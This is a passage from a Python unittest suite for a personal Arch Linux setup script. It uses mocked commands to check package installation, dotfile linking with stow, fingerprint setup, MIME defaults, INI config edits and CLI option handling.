        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("==> Installing packages: nothing to do, 2 already there\n", r.stdout)
        self.assertIn("==> Installing flatpak apps: nothing to do, 1 already there\n", r.stdout)

    def test_warn_unfolded_flags_real_dir_not_folded_link(self):
        for name in ("find", "realpath"):
            (self.bin / name).symlink_to(Path("/usr/bin") / name)
        dotset = self.root / "set"
        (dotset / "app/.config/app/sub").mkdir(parents=True)
        (dotset / "ok/.config/ok").mkdir(parents=True)
        (self.home / ".config/app/sub").mkdir(parents=True)  # unfolded: real dirs
        (self.home / ".config/ok").symlink_to(dotset / "ok/.config/ok")
        (dotset / "claude/.claude/projects/x").mkdir(parents=True)
        (self.home / ".claude/projects/x").mkdir(parents=True)  # unfolded on purpose, subdirs too
        r = self.shell(f'cd "{dotset}"; _warn_unfolded app; _warn_unfolded ok; _warn_unfolded claude')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("'app' is unfolded at ~/.config/app ", r.stdout)
        self.assertNotIn("~/.config/app/sub", r.stdout)  # top-most dir only
        self.assertNotIn("'ok'", r.stdout)
        self.assertNotIn("'claude'", r.stdout)

    def test_pacnew_overwrite_losing_repos_is_restored(self):
        (self.bin / "comm").symlink_to("/usr/bin/comm")
        self.mock("sudo", '"$@"')
        conf, mirrors = self.root / "pacman.conf", self.root / "mirrorlist"
        conf.write_text("[options]\n[cachyos]\nInclude = x\n[core]\n")
        mirrors.write_text("Server = https://a/$repo\n")
        snap = self.root / "snap"
        snap.mkdir()
        r = self.shell(f'_PACMAN_CONF="{conf}"; _mirrorlists() {{ echo "{mirrors}"; }}; _snapshot_pacman_conf "{snap}"\n'
                       f'printf "[options]\\n[core]\\n" > "{conf}"; printf "#Server = x\\n" > "{mirrors}"\n'
                       f'_restore_lost_repos "{snap}"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("[cachyos]", conf.read_text())
        self.assertIn("Server = https://a", mirrors.read_text())
        self.assertIn("dropped [cachyos]", r.stdout)
        self.assertIn("dropped every Server line", r.stdout)
        r = self.shell(f'_restore_lost_repos "{snap}"')  # nothing lost now → silent
        self.assertNotIn("dropped", r.stdout)

    def test_kernel_check(self):
        mods = self.root / "modules"
        for rel, pkg in (("7.3-cachyos", "linux-cachyos"), ("6.18-lts", "linux-cachyos-lts"), ("7.2-surf-lts", "linux-surface-lts")):
            (mods / rel).mkdir(parents=True)
            (mods / rel / "pkgbase").write_text(pkg + "\n")
        self.env["SYSUP_MODULES"] = str(mods)
        plan = Path(self.env["SYSUP_PLAN_DIR"], "paru-install.list")
        run = lambda rel: self.shell(f"uname() {{ echo {rel}; }}; check_kernel; echo N=${{#WARNINGS[@]}}").stdout
        plan.write_text("linux-cachyos\nlinux-cachyos-lts\nfish\n")
        self.assertIn("running kernel linux-cachyos-lts", run("6.18-lts"))
        plan.write_text("linux-cachyos\n")
        out = run("6.18-lts")    # lts not listed here
        self.assertIn("not one this machine lists (linux-cachyos)", out)
        plan.write_text("linux-surface\n")
        self.assertIn("none of this machine's kernels is installed", run("7.2-surf-lts"))

    def test_git_identity_kept_or_filled_with_defaults(self):
        (self.bin / "git").unlink()
        self.mock("git", 'f="$HOME/gitcfg"; k=$4; [ "$3" = user.name ] || [ "$3" = user.email ] || exit 1\n'
                         'if [ $# -eq 3 ]; then grep -m1 "^$3=" "$f" 2>/dev/null | cut -d= -f2-; exit 0; fi\n'
                         'echo "$3=$4" >> "$f"')
        # Another person's app set: no name suggested, nothing written.
        for who in ("INTERACTIVE=false", "INTERACTIVE=true"):
            r = self.shell(who + '; SYSUP_APPS=plancia; setup_git_identity; echo "${_RESULT_STATES[*]}"')
            self.assertEqual((r.returncode, r.stdout.strip()), (0, "skip"), r.stderr)
        self.assertFalse((self.home / "gitcfg").exists())
        r = self.shell('INTERACTIVE=false; SYSUP_APPS=viridjan_light; setup_git_identity; setup_git_identity')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        cfg = (self.home / "gitcfg").read_text()
        self.assertEqual(cfg, "user.name=Viridjan\nuser.email=viridjan@users.noreply.github.com\n")  # written once
        self.assertIn("git identity: Viridjan", r.stdout)

    def test_personal_steps_without_terminal_warn_instead_of_prompting(self):
        self.mock("fprintd-list", 'echo "Fingerprints for user x on Goodix:"; echo " - #0: right-index-finger"')
        r = self.shell('INTERACTIVE=false; setup_fingerprint')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("fingerprint already enrolled", r.stdout)
        self.mock("fprintd-list", 'echo "No devices available"')
        r = self.shell('INTERACTIVE=false; setup_fingerprint')
        self.assertIn("no fingerprint reader", r.stdout)

    def test_fingerprint_reset_deletes_then_enrolls(self):
        log = self.home / "fp.log"
        self.mock("fprintd-list", 'echo "Fingerprints for user x on Goodix:"; echo " - #0: right-index-finger"')
        self.mock("fprintd-delete", f'echo "delete $1" >> {log}')
        self.mock("fprintd-enroll", f'echo enroll >> {log}')
        r = self.shell('INTERACTIVE=false; reset_fingerprint')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("needs a terminal", r.stdout)
        self.assertFalse(log.exists())  # nothing deleted without a terminal
        r = self.shell('INTERACTIVE=true; reset_fingerprint')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(log.read_text().split("\n")[1], "enroll")
        self.assertTrue(log.read_text().startswith("delete "))

    def test_fingerprint_delete_only_deletes(self):
        log = self.home / "fp.log"
        self.mock("fprintd-list", 'echo "Fingerprints for user x on Goodix:"; echo " - #0: right-index-finger"')
        self.mock("fprintd-delete", f'echo "delete $1" >> {log}')
        self.mock("fprintd-enroll", f'echo enroll >> {log}')
        r = self.shell('INTERACTIVE=false; delete_fingerprint')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        lines = log.read_text().splitlines()
        self.assertEqual(len(lines), 1)
        self.assertTrue(lines[0].startswith("delete "))   # no enroll
        self.assertIn("enrolled fingerprints deleted", r.stdout)

    def test_surface_secureboot_off_needs_nothing(self):
        self.mock("bootctl", 'echo "   Secure Boot: disabled (setup)"; exit 1')  # real one exits 1 here
        r = self.shell('SYSUP_FEATURES=linux-surface; setup_surface_secureboot; SYSUP_FEATURES=; setup_surface_secureboot')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("Secure Boot disabled (setup) — no key to enroll", r.stdout)
        self.assertIn("not a Surface profile", r.stdout)
        self.assertNotIn("pacman", Path(self.env["CALLS"]).read_text() if Path(self.env["CALLS"]).exists() else "")

    def test_apply_display_sets_text_scale_only_when_given(self):
        self.mock("gsettings", 'echo "gsettings $*" >> "$CALLS"')
        r = self.shell('SYSUP_TEXT_SCALE=1.3 _apply_display; SYSUP_TEXT_SCALE= _apply_display')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(Path(self.env["CALLS"]).read_text(),
                         "gsettings set org.gnome.desktop.interface text-scaling-factor 1.3\n")

    def test_protected_conflict_disables_auto_removal(self):
        self.plan("paru-install.list", "newkernel\nfish\n")
        self.mock("pacman", '[ "$1 $2" = "-Qq linux" ] && echo linux && exit 0\nexit 0')
        self.mock("paru", '#si\nif [ "$1" = -Si ]; then printf "Name : newkernel\\nConflicts With  : linux>=6  None\\nMaintainer : x\\n"; exit 0; fi\n'
                          'printf "%s\\n" "paru $*" >> "$CALLS"; exit 0')
        r = self.shell('_install_list "$SYSUP_PLAN_DIR/paru-install.list"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("not auto-removing protected conflicts: linux", r.stdout + r.stderr)
        self.assertIn("paru -S --needed --noconfirm newkernel fish", Path(self.env["CALLS"]).read_text())

    def test_flatpak_install_failure_shows_its_cause(self):
        self.plan("paru-install.list", "")
        self.plan("flatpak-install.list", "broken.App\n")
        self.mock("pacman", 'exit 0')
        self.mock("flatpak", '[ "$1" = info ] && exit 1\n[ "$1" = install ] && { echo "error: No remote refs found for broken.App"; exit 1; }\nexit 0')
        r = self.shell('_syuu() { return 0; }\n_estimate_aur_builds() { :; }\nclean_caches() { :; }\nupdate_ollama() { :; }\n'
                       'MACHINE=desktop; install_all; print_recap')
        self.assertIn("failed to install: broken.App — error: No remote refs found", r.stdout.split("▶ Report")[-1], r.stdout + r.stderr)


    def test_check_saves_results_for_vj(self):
        r = self.shell('detect_machine() { :; }\n'
                       'AUDIT_CHECKS=(a b)\na() { _record pacman-db fail; }\nb() { warn w1; _record firmware ok; }\n'
                       'check')
        self.assertNotEqual(r.returncode, 0, r.stdout + r.stderr)
        saved = (self.home / ".state/dots/last-check.tsv").read_text()
        self.assertEqual(saved, "pacman-db\tfail\nfirmware\tok\n@warnings\t1\n")

class ActionsTests(FixtureCase):
    def test_short_a_is_actions(self):
        short, long = self.cli("-a", "bogus-id"), self.cli("--actions", "bogus-id")
        self.assertNotEqual(short.returncode, 0)
        self.assertIn("bogus-id", short.stdout + short.stderr)
        last = lambda r: (r.stdout + r.stderr).strip().splitlines()[-1]
        self.assertEqual(last(short), last(long))

    def test_help_and_completion_name_every_option(self):
        # 2026-12-23, user: the help had fallen behind.
        src = SCRIPT.read_text()
        parser = src[src.index('\n_ORIG_ARGS=("$@")'):]
        heads = re.findall(r"^\s*((?:--?[\w=*-]+\|?)+)\)", parser, re.M)
        opts = {o for h in heads for o in h.split("|") if re.fullmatch(r"--[a-z][a-z-]+", o)} | {"--dotset"}
        self.assertLess({"--pkg", "--report-name", "--clean", "--update"}, opts)
        fish = (Path(__file__).parent.parent / "dotsets/viridjan/fish/.config/fish/completions/sysup.fish").read_text()
        text = self.cli("--help").stdout
        for o in opts:
            self.assertRegex(text, rf"(?m)^  .*{o}\b", o)
            self.assertRegex(fish, rf" -l {o[2:]}( |$)", o)

    def test_help_actions_lists_ids_help_does_not(self):
        r = self.cli("-ha")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertRegex(r.stdout, r"sources +refresh package sources")
        self.assertNotIn("refresh package sources", self.cli("--help").stdout)

    """`--actions` runs exactly the given menu IDs without the menu (used by vj)."""

    STUBS = ('_ensure_dots_repo() { :; }\n_check_packages_against_malware() { :; }\n'
             'check_aur_malware() { :; }\nprint_recap() { :; }\n'
             'run_install_scripts() { echo BAD_INSTALLERS; }\n')

    def test_runs_only_selected_and_records_result(self):
        result = self.root / "result.tsv"
        r = self.shell(self.STUBS + f'SYSUP_RESULT_FILE={shlex.quote(str(result))}\n'
                       'setup_fish() { echo RAN_FISH; }\nSYSUP_ACTIONS=fish\nbootstrap')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("RAN_FISH", r.stdout)
        self.assertNotIn("BAD_INSTALLERS", r.stdout)
        self.assertIn("action:fish\tok", result.read_text())

    def test_dotfiles_phase_id_is_accepted(self):
        # First run and the Dotfiles menu pass `dotfiles` (a phase, not a menu ID).
        r = self.shell(self.STUBS + 'deploy_dotfiles() { echo RAN_DEPLOY; }\ndms_import() { echo RAN_DMS; }\n'
                       'SYSUP_ACTIONS=dotfiles\nbootstrap')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("RAN_DEPLOY", r.stdout)
        self.assertIn("RAN_DMS", r.stdout)

    def test_unknown_action_dies(self):
        r = self.shell(self.STUBS + 'SYSUP_ACTIONS="fish,bogus"\nbootstrap; echo BAD_CONTINUED')
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("unknown action: bogus", r.stderr)
        self.assertNotIn("BAD_CONTINUED", r.stdout)

    def test_phases_follow_selected_ids(self):
        r = self.shell(self.STUBS + '_run_phase() { [[ " $SKIP_PHASES " == *" $1 "* ]] || echo "RUN:$1"; }\n'
                       'SYSUP_ACTIONS="sources,audit"\nbootstrap')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual([l for l in r.stdout.split() if l.startswith("RUN:")], ["RUN:sources", "RUN:audit"])

    def test_cli_rejects_unknown_and_missing_value(self):
        for args in (("--actions=bogus",), ("--actions", "bogus")):
            with self.subTest(args=args):
                r = self.cli(*args)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("unknown action: bogus", r.stdout + r.stderr)
        r = self.cli("--actions")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("--actions needs", r.stdout + r.stderr)


class DotsetTests(FixtureCase):
    """Stow packages come from the chosen dotfile set; scripts always from the repo."""

    def setup_set(self):
        repo = self.home / "Projects/dots"
        (repo / "scripts").mkdir(parents=True)
        dotset = self.root / "set"
        for pkg in ("alpha", "beta"):
            (dotset / pkg).mkdir(parents=True)
        self.plan("stow.list", "alpha\n")
        self.mock("stow", 'printf "%s %s\\n" "$PWD" "$*" >> "$CALLS"')
        return repo, dotset

    def test_deploy_stows_selected_set_packages_and_scripts(self):
        repo, dotset = self.setup_set()
        r = self.shell(f'git() {{ :; }}\nSYSUP_DOTSET_DIR={shlex.quote(str(dotset))}\ndeploy_dotfiles')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = Path(self.env["CALLS"]).read_text().splitlines()
        self.assertIn(f"{repo} --restow --no-folding -t {self.home} scripts", calls)
        self.assertIn(f"{dotset} --restow -t {self.home} alpha", calls)
        self.assertFalse(any("beta" in c for c in calls), calls)

    def test_a_refused_password_is_not_a_conflict(self):
        """2026-12-28, user: sudo timed out and the Report said "stow conflict in 'brave'"."""
        _, dotset = self.setup_set()
        (dotset / "alpha/etc").mkdir()
        body = f'git() {{ :; }}\nSYSUP_DOTSET_DIR={shlex.quote(str(dotset))}\ndeploy_dotfiles; echo "FAILED=$_FAILED"'
        for said, conflict in (("sudo: a password is required", False),
                               ("* existing target is neither a link nor a directory: etc/x", True)):
            self.mock("sudo", f'echo "{said}" >&2; exit 1')
            r = self.shell(body)
            self.assertIn("FAILED=1", r.stdout, r.stderr)
            self.assertEqual("stow conflict in 'alpha'" in r.stdout + r.stderr, conflict, r.stdout + r.stderr)
            self.assertEqual("not linked again: sudo: a password is required" in r.stdout + r.stderr, not conflict)

    def test_deploy_is_one_row_unless_something_fails(self):
        """2026-12-28, user: the step, "niri config valid" and "stowed (23)" were three rows."""
        _, dotset = self.setup_set()
        body = f'git() {{ :; }}\nSYSUP_DOTSET_DIR={shlex.quote(str(dotset))}; _TTY=true; COLUMNS=100\ndeploy_dotfiles'
        r = self.shell(body)
        self.assertEqual(r.stdout.split("\033[K")[-1], "==> Linking settings files: 2 apps\n", r.stdout + r.stderr)
        self.assertEqual(r.stdout.count("==>"), 2, r.stdout)
        self.mock("stow", '[[ "$*" != *alpha* ]] || { echo "existing target is not owned: x" >&2; exit 1; }')
        r = self.shell(body)
        self.assertIn("==> Linking settings files...\n", r.stdout)
        self.assertIn("  -> Linking settings files: finished, 1 failed\n", r.stdout)
        self.assertNotIn("Linking settings files: 1", r.stdout)

    def test_torbrowser_links_files_only_once_downloaded(self):
        """A folded ~/.local/share/torbrowser would put the Tor Browser download in the repo."""
        repo, dotset = self.setup_set()
        (dotset / "torbrowser").mkdir()
        self.plan("stow.list", "torbrowser\n")
        body = f'git() {{ :; }}\nSYSUP_DOTSET_DIR={shlex.quote(str(dotset))}\ndeploy_dotfiles'
        r = self.shell(body)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertFalse(any("torbrowser" in c for c in Path(self.env["CALLS"]).read_text().splitlines()))
        (self.home / ".local/share/torbrowser/tbb").mkdir(parents=True)
        r = self.shell(body)
        self.assertIn(f"{dotset} --restow --no-folding -t {self.home} torbrowser",
                      Path(self.env["CALLS"]).read_text().splitlines(), r.stdout + r.stderr)

    def test_beets_links_files_only(self):
        """A folded ~/.config/beets would put library.db in the public repo."""
        _, dotset = self.setup_set()
        (dotset / "beets").mkdir()
        self.plan("stow.list", "beets\n")
        r = self.shell(f'git() {{ :; }}\nSYSUP_DOTSET_DIR={shlex.quote(str(dotset))}\ndeploy_dotfiles')
        self.assertIn(f"{dotset} --restow --no-folding -t {self.home} beets",
                      Path(self.env["CALLS"]).read_text().splitlines(), r.stdout + r.stderr)

    def test_swap_to_profile_variant_unlinks_old_package_first(self):
        repo, dotset = self.setup_set()
        (dotset / "alpha@surface").mkdir()
        state = self.home / ".state/dots"
        state.mkdir(parents=True, exist_ok=True)
        (state / "stowed-pkgs").write_text("alpha\n")
        self.plan("stow.list", "alpha@surface\n")
        r = self.shell(f'git() {{ :; }}\nSYSUP_DOTSET_DIR={shlex.quote(str(dotset))}\ndeploy_dotfiles')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = [c for c in Path(self.env["CALLS"]).read_text().splitlines() if "scripts" not in c]
        self.assertEqual(calls[:2], [f"{dotset} -D -d {dotset} -t {self.home} alpha",
                                     f"{dotset} --restow -t {self.home} alpha@surface"])

    def test_dead_links_are_pruned_before_stow(self):
        # Stale links from the pre-dotsets layout made stow fail with "not owned".
        repo, dotset = self.setup_set()
        for name in ("find", "realpath"):
            (self.bin / name).symlink_to(Path("/usr/bin") / name)
        (self.home / ".config").mkdir(exist_ok=True)
        dead = self.home / ".config/gtk-4.0"
        dead.symlink_to(repo / "gtk-4.0/.config/gtk-4.0")
        self.mock("stow", f'[ -L {shlex.quote(str(dead))} ] && echo STALE >> "$CALLS"; :')
        r = self.shell(f'git() {{ :; }}\nSYSUP_DOTSET_DIR={shlex.quote(str(dotset))}\ndeploy_dotfiles')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = Path(self.env["CALLS"])
        self.assertFalse(calls.exists() and "STALE" in calls.read_text(), r.stdout)
        self.assertFalse(dead.is_symlink())

    def test_dotset_none_links_only_scripts(self):
        repo, _ = self.setup_set()
        r = self.shell('git() { :; }\nSYSUP_DOTSET_DIR=""\ndeploy_dotfiles')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = Path(self.env["CALLS"]).read_text().splitlines()
        self.assertEqual(calls, [f"{repo} --restow --no-folding -t {self.home} scripts"])

    def test_niri_links_point_into_set_and_profile_dir(self):
        dotset = self.root / "set"
        (dotset / "niri/.config/niri").mkdir(parents=True)
        (dotset / "niri/.config/niri/config.kdl").write_text("main")
        (self.home / ".config/niri").mkdir(parents=True, exist_ok=True)
        (self.home / ".config/niri/widgets.qml").symlink_to(dotset / "niri/.config/niri/widgets.qml")   # panel removed
        (dotset / "surface/.config/niri/cfg").mkdir(parents=True)
        (dotset / "surface/.config/niri/cfg/display.kdl").write_text("disp")
        r = self.shell(f'SYSUP_DOTSET_DIR={shlex.quote(str(dotset))}\nMACHINE=surface\n_stow_niri_cfg')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        live = self.home / ".config/niri"
        self.assertEqual(Path(os.readlink(live / "config.kdl")), dotset / "niri/.config/niri/config.kdl")
        self.assertFalse((live / "widgets.qml").is_symlink())
        self.assertEqual(Path(os.readlink(live / "cfg/display.kdl")), dotset / "surface/.config/niri/cfg/display.kdl")

    def test_dms_sync_without_dotset_warns_and_copies_nothing(self):
        live = self.home / ".config/niri/dms"
        live.mkdir(parents=True)
        (live / "binds.kdl").write_text("live")
        r = self.shell('SYSUP_DOTSET_DIR=""\ndms_import; dms_export')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(r.stdout.count("no dotfile set"), 2, r.stdout)
        self.assertEqual((live / "binds.kdl").read_text(), "live")

    UPDATE = """
_greetd_config_owner() { :; }  # Dotfile tests must not inspect the host greeter.
detect_machine() { :; }; _wait_online() { return 1; }; install_all() { echo INSTALL; }
check_held_updates() { :; }; _refresh_update_count() { :; }; enable_services() { :; }; optimize_system() { :; }; check_flatpak_orphans() { :; }; _prune_before_update() { :; }; _keyboard_layout() { :; }
deploy_dotfiles() { echo LINK; }; _backup_dotset() { echo "BACKUP $1"; }
"""

    def dms_dirs(self):
        (self.bin / "cmp").symlink_to("/usr/bin/cmp")
        repo = self.home / "Projects/dots/niri/.config/niri/dms"
        live = self.home / ".config/niri/dms"
        for d in (repo, live):
            d.mkdir(parents=True)
            for name in ("alttab", "binds", "cursor", "layout", "windowrules", "wpblur", "colors"):
                (d / f"{name}.kdl").write_text("same")
        return repo, live

    def test_update_links_dotfiles_and_applies_new_binds(self):
        # 2026-12-14: a pulled shortcut never reached machines that only run --update.
        repo, live = self.dms_dirs()
        (repo / "binds.kdl").write_text("new bind")
        (repo / "cursor.kdl").write_text("")                   # no override in the repo
        (live / "cursor.kdl").write_text("generated by DMS")
        r = self.shell(self.UPDATE + "update")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual([l for l in r.stdout.splitlines() if l in ("INSTALL", "LINK", "BACKUP live-dms")],
                         ["INSTALL", "LINK", "BACKUP live-dms"])
        self.assertEqual((live / "binds.kdl").read_text(), "new bind")
        self.assertEqual((live / "cursor.kdl").read_text(), "generated by DMS")
        # Nothing left to apply: no copy and no backup rotation.
        r = self.shell(self.UPDATE + "update")
        self.assertIn("desktop settings (DMS): up to date", r.stdout)
        self.assertNotIn("BACKUP", r.stdout)

    def test_update_without_dotset_or_dms_does_not_warn(self):
        for setup in ('SYSUP_DOTSET_DIR=""', ":"):             # no set; no live DMS dir
            r = self.shell(self.UPDATE + setup + "\nupdate")
            self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
            self.assertIn("LINK", r.stdout)
            self.assertNotIn("WARNING", r.stdout)


class BuildPriorityTests(FixtureCase):
    """Package builds must not outrank games: lowest CPU and idle I/O priority."""

    def setUp(self):
        super().setUp()
        self.mock("paru", 'echo "paru NICE=$(nice) LC=${LC_TIME:-unset} $*" >> "$CALLS"; exit 0')
        self.mock("pacman", "exit 0")

    def calls(self):
        return [l for l in Path(self.env["CALLS"]).read_text().splitlines() if l.startswith("paru ")]

    def test_install_runs_paru_at_lowest_priority(self):
        self.plan("pkgs.list", "one\n")
        r = self.shell('_install_list "$SYSUP_PLAN_DIR/pkgs.list"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("paru NICE=19", self.calls()[0])

    def test_terminal_run_uses_a_pty_and_keeps_args(self):
        # pacman draws progress bars only on a tty; stdout is the log tee.
        self.mock("script", 'echo "script $1 SHELL=$SHELL" >> "$CALLS"; bash -c "$2"')
        r = self.shell('_pty_ok() { true; }\n_paru -S --ignore "a b" one')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        lines = Path(self.env["CALLS"]).read_text().splitlines()
        self.assertEqual(lines[0], "script -qefc SHELL=/bin/bash")
        self.assertTrue(lines[1].startswith("paru NICE=19 ") and lines[1].endswith(" -S --ignore a b one"), lines)

    def test_pty_output_is_cleaned_before_failure_parsing(self):
        # colour codes and \r redraws must not hide "error: packages failed to build".
        self.mock("paru", 'printf "(1/2) x  10%%\\r(1/2) x 100%%\\r\\n'
                          '\\033[1;31merror:\\033[0m packages failed to build: foo-1\\r\\n"; exit 1')
        r = self.shell('_syuu || true\necho "DETAIL=$SYUU_FAIL_DETAIL"')
        self.assertIn("DETAIL=AUR build failed: foo-1", r.stdout)
        log = self.root / "log"
        log.write_bytes(b"a\x1b[1;34mb\x1b[0m\r\n(1/2) x  10%\r(1/2) x 100%\r\nplain\n")
        self.shell(f'_clean_log "{log}"')
        self.assertEqual(log.read_text(), "ab\n(1/2) x 100%\nplain\n")

    def test_upgrade_runs_at_lowest_priority_with_c_time(self):
        r = self.shell('_estimate_aur_builds() { :; }\n_syuu')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertTrue(self.calls()[0].startswith("paru NICE=19 LC=C -Syuu"), self.calls())


class MimeDefaultsTests(FixtureCase):
    """[mime] app = ["video/*"]: every video type the app declares gets it as default; set ones are skipped."""

    def test_adds_only_missing_video_types(self):
        apps = self.root / "apps"
        apps.mkdir()
        (apps / "vlc.desktop").write_text("[Desktop Entry]\nMimeType=video/mp4;audio/ogg;video/ogg;"
                                          "application/vnd.rn-realmedia;application/x-cue;text/x-x;\n")
        (apps / "generic-icons").write_text("application/vnd.rn-realmedia:video-x-generic\n"
                                            "application/x-cue:audio-x-generic\n")
        (self.home / ".config").mkdir(exist_ok=True)
        (self.home / ".config/mimeapps.list").write_text("[Default Applications]\nvideo/mp4=vlc.desktop\n")
        Path(self.env["SYSUP_PLAN_DIR"], "mime.list").write_text(
            "vlc.desktop\tvideo/*\nvlc.desktop\ttext/x-x\nmissing.desktop\tvideo/*\n")
        self.mock("xdg-mime", 'echo "xdg-mime $*" >> "$CALLS"')
        self.mock("kbuildsycoca6", 'echo kbuildsycoca6 >> "$CALLS"')
        r = self.shell(f'SYSUP_APPS_DIR="{apps}" SYSUP_MIME_DIR="{apps}" _mime_defaults')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(Path(self.env["CALLS"]).read_text(),
                         "xdg-mime default vlc.desktop video/ogg\n"
                         "xdg-mime default vlc.desktop application/vnd.rn-realmedia\n"
                         "xdg-mime default vlc.desktop text/x-x\nkbuildsycoca6\n")

    def test_exact_type_beats_another_apps_wildcard(self):
        # 2026-12-26: text/html is Brave's, the other text/* types are the editor's.
        apps = self.root / "apps"
        apps.mkdir()
        (apps / "edit.desktop").write_text("[Desktop Entry]\nMimeType=text/plain;text/html;\n")
        (apps / "web.desktop").write_text("[Desktop Entry]\nMimeType=text/html;\n")
        (apps / "generic-icons").write_text("")
        (self.home / ".config").mkdir(exist_ok=True)
        (self.home / ".config/mimeapps.list").write_text("[Default Applications]\ntext/html=web.desktop\n")
        Path(self.env["SYSUP_PLAN_DIR"], "mime.list").write_text("edit.desktop\ttext/*\nweb.desktop\ttext/html\n")
        self.mock("xdg-mime", 'echo "xdg-mime $*" >> "$CALLS"')
        self.mock("kbuildsycoca6", "")
        r = self.shell(f'SYSUP_APPS_DIR="{apps}" SYSUP_MIME_DIR="{apps}" _mime_defaults')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(Path(self.env["CALLS"]).read_text(), "xdg-mime default edit.desktop text/plain\n")

    def test_app_later_in_a_types_list_is_left_alone(self):
        # 2026-12-26: mimeapps.list is shared; the desktop has zed, the Surface falls back to the editor.
        apps = self.root / "apps"
        apps.mkdir()
        (apps / "edit.desktop").write_text("[Desktop Entry]\nMimeType=text/x-c++src;text/css;\n")
        (apps / "generic-icons").write_text("")
        (self.home / ".config").mkdir(exist_ok=True)
        (self.home / ".config/mimeapps.list").write_text(
            "[Default Applications]\ntext/x-c++src=zed.desktop;edit.desktop\ntext/css=zed.desktop;my-edit.desktop\n")
        Path(self.env["SYSUP_PLAN_DIR"], "mime.list").write_text("edit.desktop\ttext/*\n")
        self.mock("xdg-mime", 'echo "xdg-mime $*" >> "$CALLS"')
        self.mock("kbuildsycoca6", "")
        r = self.shell(f'SYSUP_APPS_DIR="{apps}" SYSUP_MIME_DIR="{apps}" _mime_defaults')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(Path(self.env["CALLS"]).read_text(), "xdg-mime default edit.desktop text/css\n")


class IniSettingsTests(FixtureCase):
    """[[ini]] entries: the key is set in its section, only while `app` is not running."""

    CONF = "[AddNewTorrentDialog]\nSavePathHistory=/x\n\n[BitTorrent]\nSession\\Port=1\n\n[GUI]\nA=1\n"

    def setUp(self):
        super().setUp()
        self.conf = self.home / ".config/qBittorrent/qBittorrent.conf"
        self.conf.parent.mkdir(parents=True)
        self.dir = "/mnt/data/Downloads"
        Path(self.env["SYSUP_PLAN_DIR"], "ini.list").write_text(
            f"~/.config/qBittorrent/qBittorrent.conf\tBitTorrent\tSession\\DefaultSavePath\t{self.dir}\tqbittorrent\n")
        self.mock("pgrep", "exit 1")

    def run_it(self):
        r = self.shell("_ini_settings")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_one_summary_line_for_changed_keys_only(self):
        # 2026-12-18, user: 40 KDE shortcut lines per deploy; now one line, and none when nothing changed.
        self.conf.write_text(self.CONF)
        r = self.shell("_ini_settings")
        self.assertEqual(r.stdout.count("app settings changed: qBittorrent.conf (1)"), 1, r.stdout)
        self.assertNotIn("DefaultSavePath=", r.stdout)
        self.assertNotIn("app settings", self.shell("_ini_settings").stdout)

    def test_sets_key_in_its_section_idempotently(self):
        self.conf.write_text(self.CONF)
        self.run_it()
        want = self.CONF.replace("Session\\Port=1\n", f"Session\\Port=1\nSession\\DefaultSavePath={self.dir}\n", 1)
        self.assertEqual(self.conf.read_text(), want)
        self.conf.write_text(self.conf.read_text().replace(self.dir, "/old"))
        self.run_it()
        self.assertEqual(self.conf.read_text(), want)

    def test_symlinked_config_stays_a_link_and_keeps_mode(self):
        target = self.root / "repo-qBittorrent.conf"
        target.write_text(self.CONF)
        target.chmod(0o640)
        self.conf.symlink_to(target)
        self.run_it()
        self.assertTrue(self.conf.is_symlink())
        self.assertIn("DefaultSavePath", target.read_text())
        self.assertEqual(target.stat().st_mode & 0o777, 0o640)

    def test_missing_config_gets_section(self):
        self.run_it()
        self.assertEqual(self.conf.read_text(), f"[BitTorrent]\nSession\\DefaultSavePath={self.dir}\n")

    def test_untouched_while_running(self):
        self.conf.write_text(self.CONF)
        self.mock("pgrep", "exit 0")
        self.run_it()
        self.assertEqual(self.conf.read_text(), self.CONF)


class NoBootSplashTests(FixtureCase):
    """optimize drops `splash` from the kernel command line (limine and GRUB)."""

    def setUp(self):
        super().setUp()
        self.limine, self.grub = self.root / "limine", self.root / "grub"
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; case "$1" in limine-update|grub-mkconfig) exit 0;; esac; "$@"')

    def run_it(self):
        self.env.update(SYSUP_LIMINE_DEFAULT=str(self.limine), SYSUP_GRUB_DEFAULT=str(self.grub))
        r = self.shell('_no_boot_splash; echo "FAILED=$_FAILED"')
